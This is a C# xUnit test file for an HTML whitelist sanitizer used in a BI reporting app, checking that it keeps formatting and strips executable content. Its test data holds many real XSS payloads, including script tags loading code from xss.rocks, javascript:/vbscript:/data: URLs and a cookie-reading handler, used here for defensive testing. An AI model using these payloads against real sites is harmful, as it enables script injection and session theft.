using Bi.Application.Reports;
using Xunit;

namespace Bi.Tests;

/// <summary>报表富文本的白名单清洗：保留排版，去掉一切能执行脚本、冒充界面、跳到危险地址的内容</summary>
public class RichTextSanitizerTests
{
    private static string Clean(string? html) => RichTextSanitizer.Sanitize(html);

    [Fact]
    public void Keeps_Common_Formatting_And_Text()
    {
        const string html = "<p style=\"text-align:center; font-size:14px\"><strong>门诊</strong>人次 <em>同比</em> <u>上升</u></p>"
                            + "<ul><li>第一项</li><li>第二项</li></ul><h2 style=\"color:#f00\">标题</h2><br/>结束";
        Assert.Equal("<p style=\"text-align: center; font-size: 14px\"><strong>门诊</strong>人次 <em>同比</em> <u>上升</u></p>"
                     + "<ul><li>第一项</li><li>第二项</li></ul><h2 style=\"color: #f00\">标题</h2><br>结束", Clean(html));
    }

    [Fact]
    public void Keeps_Tables_And_Links()
    {
        const string html = "<table><thead><tr><th colspan=\"2\">费用</th></tr></thead><tbody><tr><td rowspan=\"3\">x</td><td>1</td></tr></tbody></table>"
                            + "<a href=\"https://example.com/a?b=1&amp;c=2\" title=\"说明\">详情</a> <a href=\"/panel/preview/2\">面板</a> <a href=\"mailto:a@b.c\">邮件</a>";
        var result = Clean(html);
        Assert.Contains("<th colspan=\"2\">费用</th>", result);
        Assert.Contains("<td rowspan=\"3\">x</td>", result);
        Assert.Contains("<a href=\"https://example.com/a?b=1&amp;c=2\" title=\"说明\">详情</a>", result);
        Assert.Contains("<a href=\"/panel/preview/2\">面板</a>", result);
        Assert.Contains("<a href=\"mailto:a@b.c\">邮件</a>", result);
    }

    [Theory]
    [InlineData("<script>alert(1)</script>正文", "正文")]
    [InlineData("<SCRIPT SRC=http://x/y.js></SCRIPT>正文", "正文")]
    [InlineData("<script>var a = '<script>'; if (a < b) foo();</script>正文", "正文")]
    [InlineData("<script>没闭合 тоже 丢弃", "")]
    [InlineData("<style>body{display:none}</style>正文", "正文")]
    [InlineData("<iframe src=\"https://evil.example\"></iframe>正文", "正文")]
    [InlineData("<object data=\"x\"></object><embed src=\"x\">正文", "正文")]
    [InlineData("<template><img src=x onerror=alert(1)></template>正文", "正文")]
    [InlineData("<textarea><script>alert(1)</script>正文", "")]
    [InlineData("<svg><style><img src=x onerror=alert(1)></style></svg>正文", "正文")]
    [InlineData("<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>正文", "正文")]
    [InlineData("<math><mtext></math><img src=x onerror=alert(1)>正文", "<img src=\"x\">正文")]
    [InlineData("<!-- <script>alert(1)</script> -->正文", "正文")]
    [InlineData("<!DOCTYPE html><html><body>正文</body></html>", "正文")]
    [InlineData("<![CDATA[<script>alert(1)</script>]]>正文", "alert(1)]]&gt;正文")]
    public void Drops_Code_And_Foreign_Content(string html, string expected)
    {
        Assert.Equal(expected, Clean(html));
    }

    [Theory]
    [InlineData("<img src=x onerror=alert(1)>", "<img src=\"x\">")]
    [InlineData("<img src=x ONERROR=\"alert(1)\" alt=\"图\" title=\"t\">", "<img src=\"x\" alt=\"图\" title=\"t\">")]
    [InlineData("<div onclick=\"x()\" onmouseover=\"y()\" id=\"app\" name=\"global\" class=\"el-overlay\" data-x=\"1\">文字</div>", "<div>文字</div>")]
    [InlineData("<a href=\"https://a.b\" target=\"_blank\" rel=\"x\" tabindex=\"1\" download=\"x\">链</a>", "<a href=\"https://a.b\">链</a>")]
    [InlineData("<form action=\"/x\"><input type=\"text\" value=\"a\" onfocus=\"x()\"><button onclick=\"x()\">按钮</button></form>", "按钮")]
    [InlineData("<td colspan=\"2\" bgcolor=\"red\" headers=\"h\">c</td>", "<td colspan=\"2\">c</td>")]
    [InlineData("<img src=x width=\"99999\" height=\"abc\">", "<img src=\"x\">")]
    public void Removes_Event_Handlers_And_Attributes_Outside_Whitelist(string html, string expected)
    {
        Assert.Equal(expected, Clean(html));
    }

    [Theory]
    [InlineData("<a href=\"javascript:alert(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"JaVaScRiPt:alert(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"  javascript:alert(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"java\tscript:alert(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"java\nscript:alert(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"javascript&#58;alert(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"javascript&#x3A;alert(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"&#106;avascript:alert(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"vbscript:msgbox(1)\">x</a>", "<a>x</a>")]
    [InlineData("<a href=\"data:text/html;base64,PHNjcmlwdD4=\"><span>x</span></a>", "<a><span>x</span></a>")]
    [InlineData("<img src=\"data:image/svg+xml;base64,PHN2Zz4=\">", "<img>")]
    [InlineData("<img src=\"data:image/png;base64,iVBORw0KGgo=\">", "<img>")]
    [InlineData("<a href=\"//cdn.example/x\">x</a>", "<a href=\"//cdn.example/x\">x</a>")]
    [InlineData("<a href=\"#sec\">x</a>", "<a href=\"#sec\">x</a>")]
    [InlineData("<a href=\"../a/b.html\">x</a>", "<a href=\"../a/b.html\">x</a>")]
    [InlineData("<a href=\"HTTP://A.B/X\">x</a>", "<a href=\"HTTP://A.B/X\">x</a>")]
    [InlineData("<a href=\"java\u0001script:alert(1)\">x</a>", "<a>x</a>")]
    public void Allows_Only_Safe_Url_Schemes(string html, string expected)
    {
        Assert.Equal(expected, Clean(html));
    }

    [Theory]
    [InlineData("<p style=\"color:red; position:fixed; top:0; expression(alert(1)); background:url(x)\">x</p>", "<p style=\"color: red\">x</p>")]
    [InlineData("<p style=\"font-family:&quot;Microsoft YaHei&quot;, sans-serif; z-index:9999\">x</p>", "<p style=\"font-family: &quot;Microsoft YaHei&quot;, sans-serif\">x</p>")]
    [InlineData("<p style=\"color:expression(window.x=1)\">x</p>", "<p>x</p>")]
    [InlineData("<p style=\"background-color:url(javascript:alert(1))\">x</p>", "<p>x</p>")]
    [InlineData("<p style=\"color:\\000062\\00006c\\000061\\000063\\00006b\">x</p>", "<p>x</p>")]
    [InlineData("<p style=\"margin-left:9999px; width:9999px; display:none; opacity:0\">x</p>", "<p>x</p>")]
    public void Style_Keeps_Only_Text_Appearance(string html, string expected)
    {
        Assert.Equal(expected, Clean(html));
    }

    [Fact]
    public void Closes_Unclosed_Tags_And_Drops_Stray_Closing_Tags()
    {
        Assert.Equal("<div><p><strong>粗体</strong></p></div>", Clean("<div><p><strong>粗体"));
        Assert.Equal("<b>a</b>b", Clean("</p><b>a</b></div>b</span>"));
        // <div/> 里的斜杠浏览器是忽略的，照样要闭合
        Assert.Equal("<div><span>a</span></div>", Clean("<div/><span>a</span>"));
    }

    [Theory]
    [InlineData("a < b 且 b > c", "a &lt; b 且 b &gt; c")]
    [InlineData("&lt;script&gt;alert(1)&lt;/script&gt;", "&lt;script&gt;alert(1)&lt;/script&gt;")]
    [InlineData("&#60;script&#62;alert(1)&#60;/script&#62;", "&lt;script&gt;alert(1)&lt;/script&gt;")]
    // 不换行空格（&nbsp; / &#160;）解码后是同一个字符，再编码成数字实体
    [InlineData("张 &amp; 李&nbsp;王", "张 &amp; 李&#160;王")]
    [InlineData("张 &amp; 李&#160;王", "张 &amp; 李&#160;王")]
    [InlineData("<p>&amp;lt;b&amp;gt;</p>", "<p>&amp;lt;b&amp;gt;</p>")]
    public void Text_Is_Escaped(string html, string expected)
    {
        Assert.Equal(expected, Clean(html));
    }

    /// <summary>常见的绕过写法：输出里不能残留任何可执行的东西</summary>
    [Theory]
    [InlineData("<img \"\"\"><script>alert(\"XSS\")</script>\">")]
    [InlineData("<IMG SRC=`javascript:alert(\"RSnake says, 'XSS'\")`>")]
    [InlineData("<IMG SRC=JaVaScRiPt:alert('XSS')>")]
    [InlineData("<IMG SRC=javascript:alert(String.fromCharCode(88,83,83))>")]
    [InlineData("<IMG \"\"\"><SCRIPT>alert(\"XSS\")</SCRIPT>\">")]
    [InlineData("<SCRIPT SRC=http://xss.rocks/xss.js?< B >")]
    [InlineData("<SCRIPT>document.write(\"<SCRI\");</SCRIPT>PT SRC=\"httx://xss.rocks/xss.js\"></SCRIPT>")]
    [InlineData("<SCRIPT/XSS SRC=\"http://xss.rocks/xss.js\"></SCRIPT>")]
    [InlineData("<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert(\"XSS\")>")]
    [InlineData("<SCRIPT/SRC=\"http://xss.rocks/xss.js\"></SCRIPT>")]
    [InlineData("<<SCRIPT>alert(\"XSS\");//\\<</SCRIPT>")]
    [InlineData("<SCRIPT SRC=//xss.rocks/.j>")]
    [InlineData("<IMG SRC=\"javascript:alert('XSS')\"")]
    [InlineData("<iframe src=http://xss.rocks/scriptlet.html <")]
    [InlineData("</script><script>alert('XSS');</script>")]
    [InlineData("</TITLE><SCRIPT>alert(\"XSS\");</SCRIPT>")]
    [InlineData("<INPUT TYPE=\"IMAGE\" SRC=\"javascript:alert('XSS');\">")]
    [InlineData("<BODY BACKGROUND=\"javascript:alert('XSS')\">")]
    [InlineData("<IMG DYNSRC=\"javascript:alert('XSS')\">")]
    [InlineData("<IMG LOWSRC=\"javascript:alert('XSS')\">")]
    [InlineData("<STYLE>li {list-style-image: url(\"javascript:alert('XSS')\");}</STYLE><UL><LI>XSS</br>")]
    [InlineData("<IMG SRC='vbscript:msgbox(\"XSS\")'>")]
    [InlineData("<BODY ONLOAD=alert('XSS')>")]
    [InlineData("<BGSOUND SRC=\"javascript:alert('XSS');\">")]
    [InlineData("<BR SIZE=\"&{alert('XSS')}\">")]
    [InlineData("<LINK REL=\"stylesheet\" HREF=\"javascript:alert('XSS');\">")]
    [InlineData("<STYLE>@import'http://xss.rocks/xss.css';</STYLE>")]
    [InlineData("<META HTTP-EQUIV=\"Link\" Content=\"<http://xss.rocks/xss.css>; REL=stylesheet\">")]
    [InlineData("<STYLE>BODY{-moz-binding:url(\"http://xss.rocks/xssmoz.xml#xss\")}</STYLE>")]
    [InlineData("<IMG STYLE=\"xss:expr/*XSS*/ession(alert('XSS'))\">")]
    [InlineData("<XSS STYLE=\"behavior: url(xss.htc);\">")]
    [InlineData("<STYLE>.XSS{background-image:url(\"javascript:alert('XSS')\");}</STYLE><A CLASS=XSS></A>")]
    [InlineData("<STYLE type=\"text/css\">BODY{background:url(\"javascript:alert('XSS')\")}</STYLE>")]
    [InlineData("<!--[if gte IE 4]><SCRIPT>alert('XSS');</SCRIPT><![endif]-->")]
    [InlineData("<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=javascript:alert('XSS');\">")]
    [InlineData("<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=data:text/html base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K\">")]
    [InlineData("<IFRAME SRC=\"javascript:alert('XSS');\"></IFRAME>")]
    [InlineData("<IFRAME SRC=# onmouseover=\"alert(document.cookie)\"></IFRAME>")]
    [InlineData("<FRAMESET><FRAME SRC=\"javascript:alert('XSS');\"></FRAMESET>")]
    [InlineData("<TABLE BACKGROUND=\"javascript:alert('XSS')\"><TR><TD>x</TD></TR></TABLE>")]
    [InlineData("<DIV STYLE=\"background-image: url(javascript:alert('XSS'))\">")]
    [InlineData("<BASE HREF=\"javascript:alert('XSS');//\">")]
    [InlineData("<OBJECT TYPE=\"text/x-scriptlet\" DATA=\"http://xss.rocks/scriptlet.html\"></OBJECT>")]
    [InlineData("<EMBED SRC=\"data:image/svg+xml;base64,PHN2ZyB4bWxuczpzdmc9Imh0dH A6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHhtbG5zOnhsaW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hsaW5rIiB2ZXJzaW9uPSIxLjAiIHg9IjAiIHk9IjAiIHdpZHRoPSIxOTQiIGhlaWdodD0iMjAwIiBpZD0ieHNzIj48c2NyaXB0IHR5cGU9InRleHQvZWNtYXNjcmlwdCI+YWxlcnQoIlh TUyIpOzwvc2NyaXB0Pjwvc3ZnPg==\" type=\"image/svg+xml\" AllowScriptAccess=\"always\"></EMBED>")]
    [InlineData("<SCRIPT a=\">\" SRC=\"httx://xss.rocks/xss.js\"></SCRIPT>")]
    [InlineData("<SCRIPT =\">\" SRC=\"httx://xss.rocks/xss.js\"></SCRIPT>")]
    [InlineData("<SCRIPT a=\">'>\" SRC=\"httx://xss.rocks/xss.js\"></SCRIPT>")]
    [InlineData("<A HREF=\"http://66.102.7.147/\">XSS</A>")]
    [InlineData("<svg/onload=alert(1)>")]
    [InlineData("<details open ontoggle=alert(1)>")]
    [InlineData("<video><source onerror=\"javascript:alert(1)\">")]
    [InlineData("<math><mi//xlink:href=\"data:x,<script>alert(1)</script>\">")]
    [InlineData("<form><button formaction=javascript:alert(1)>x")]
    [InlineData("<isindex action=javascript:alert(1) type=submit value=click>")]
    [InlineData("<a href=\"javas&#99;ript:alert(1)\">x</a>")]
    public void Known_Xss_Payloads_Leave_Nothing_Executable(string payload)
    {
        var result = Clean(payload);
        var lower = result.ToLowerInvariant();
        Assert.DoesNotContain("<script", lower);
        Assert.DoesNotContain("javascript:", lower);
        Assert.DoesNotContain("vbscript:", lower);
        Assert.DoesNotContain("onerror", lower);
        Assert.DoesNotContain("onload", lower);
        Assert.DoesNotContain("ontoggle", lower);
        Assert.DoesNotContain("expr", lower);
        Assert.DoesNotContain("url(", lower);
        Assert.DoesNotContain("data:", lower);
        // 输出里的每个 "<" 都必须是我们自己拼出来的标签
        foreach (System.Text.RegularExpressions.Match tag in System.Text.RegularExpressions.Regex.Matches(result, "<[^>]*>"))
            Assert.Matches("^</?(p|div|span|br|hr|b|strong|i|em|u|s|del|sub|sup|h[1-6]|ul|ol|li|blockquote|pre|code|a|table|thead|tbody|tfoot|tr|td|th|img)( [^<>]*)?>$", tag.Value);
    }

    [Fact]
    public void Handles_Empty_And_Overlong_Input()
    {
        Assert.Equal(string.Empty, Clean(null));
        Assert.Equal(string.Empty, Clean(""));
        Assert.Equal(string.Empty, Clean("   "));
        var longText = new string('a', RichTextSanitizer.MaxLength + 500);
        Assert.Equal(RichTextSanitizer.MaxLength, Clean(longText).Length);
    }

    [Theory]
    [InlineData("https://a.b/x?y=1", "https://a.b/x?y=1")]
    [InlineData("HTTP://A.B/X", "HTTP://A.B/X")]
    [InlineData("mailto:a@b.c", "mailto:a@b.c")]
    [InlineData("/report/view/1", "/report/view/1")]
    [InlineData("javascript:alert(1)", null)]
    [InlineData("data:image/png;base64,AAAA", null)]
    [InlineData("java\tscript:alert(1)", null)]
    [InlineData(" ftp://x ", null)]
    [InlineData("", null)]
    public void SafeUrl_Rules(string input, string? expected)
    {
        Assert.Equal(expected, RichTextSanitizer.SafeUrl(input));
    }
}
